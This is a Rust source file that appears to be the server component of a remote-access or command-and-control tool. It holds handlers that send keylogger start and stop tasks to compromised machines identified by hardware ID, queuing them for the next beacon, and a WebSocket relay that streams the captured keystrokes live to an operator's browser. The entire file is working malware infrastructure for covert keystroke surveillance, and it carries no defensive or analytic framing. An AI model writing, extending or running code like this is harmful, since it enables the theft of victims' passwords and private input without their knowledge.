use crate::{
    auth::OperatorInfo,
    error::ApiResult,
    state::AppState,
};
use axum::{
    extract::{
        ws::{Message, WebSocket},
        Path, State, WebSocketUpgrade,
    },
    response::Response,
    Json,
};
use shared::models::keylogger::KeyloggerAction;
use shared::protocol::command::{PLUGIN_KEYLOGGER, ACTION_KEYLOGGER};
use tokio::sync::broadcast;
use futures::{SinkExt, StreamExt};

pub async fn keylogger_action(
    _operator: OperatorInfo,
    Path(hwid): Path<String>,
    State(state): State<AppState>,
    Json(req): Json<KeyloggerAction>,
) -> ApiResult<Json<serde_json::Value>> {
    let dispatched = crate::db::dispatch_or_queue_task(
        &state,
        &hwid,
        PLUGIN_KEYLOGGER,
        ACTION_KEYLOGGER,
        &req,
    )
    .await?;

    let message = if dispatched {
        "Keylogger action dispatched in real-time"
    } else {
        "Keylogger action queued for next beacon"
    };

    Ok(Json(serde_json::json!({
        "status": "ok",
        "message": message
    })))
}

pub async fn keylogger_ws(
    _operator: OperatorInfo,
    Path(hwid): Path<String>,
    State(state): State<AppState>,
    ws: WebSocketUpgrade,
) -> ApiResult<Response> {
    let rx = {
        let tx = state.keylogger_relays.entry(hwid.clone()).or_insert_with(|| {
            let (tx, _) = broadcast::channel(256);
            tx
        });
        tx.value().subscribe()
    };

    Ok(ws.on_upgrade(move |socket| keylogger_ws_handler(socket, rx, hwid, state)))
}

async fn keylogger_ws_handler(
    socket: WebSocket,
    mut rx: broadcast::Receiver<String>,
    hwid: String,
    state: AppState,
) {
    tracing::info!("Operator Keylogger WebSocket connected for {}", hwid);

    let (mut ws_sender, mut ws_receiver) = socket.split();

    // Task to relay broadcasted keystrokes to the WebSocket client (the operator's browser)
    let hwid_clone = hwid.clone();
    let mut relay_to_operator = tokio::spawn(async move {
        loop {
            match rx.recv().await {
                Ok(msg) => {
                    if ws_sender.send(Message::Text(msg.into())).await.is_err() {
                        break;
                    }
                }
                Err(broadcast::error::RecvError::Lagged(n)) => {
                    tracing::warn!("WS keylogger operator lagged, skipped {} messages for {}", n, hwid_clone);
                }
                Err(broadcast::error::RecvError::Closed) => break,
            }
        }
    });

    // Wait for either the sender task to finish, or the receiver to get a close frame/error
    tokio::select! {
        _ = &mut relay_to_operator => {}
        _ = async {
            while let Some(msg) = ws_receiver.next().await {
                if msg.is_err() {
                    break;
                }
            }
        } => {
            relay_to_operator.abort();
        }
    }

    tracing::info!("Operator Keylogger WebSocket disconnected for {}", hwid);
    // Clean up channel if no more operators are connected, and automatically send Stop command
    if state.keylogger_relays.remove_if(&hwid, |_, tx| tx.receiver_count() == 0).is_some() {
        tracing::info!("No more operators watching keylogger for {}, automatically sending Stop action", hwid);
        let _ = crate::db::dispatch_or_queue_task(
            &state,
            &hwid,
            PLUGIN_KEYLOGGER,
            ACTION_KEYLOGGER,
            &KeyloggerAction::Stop,
        )
        .await;
    }
}
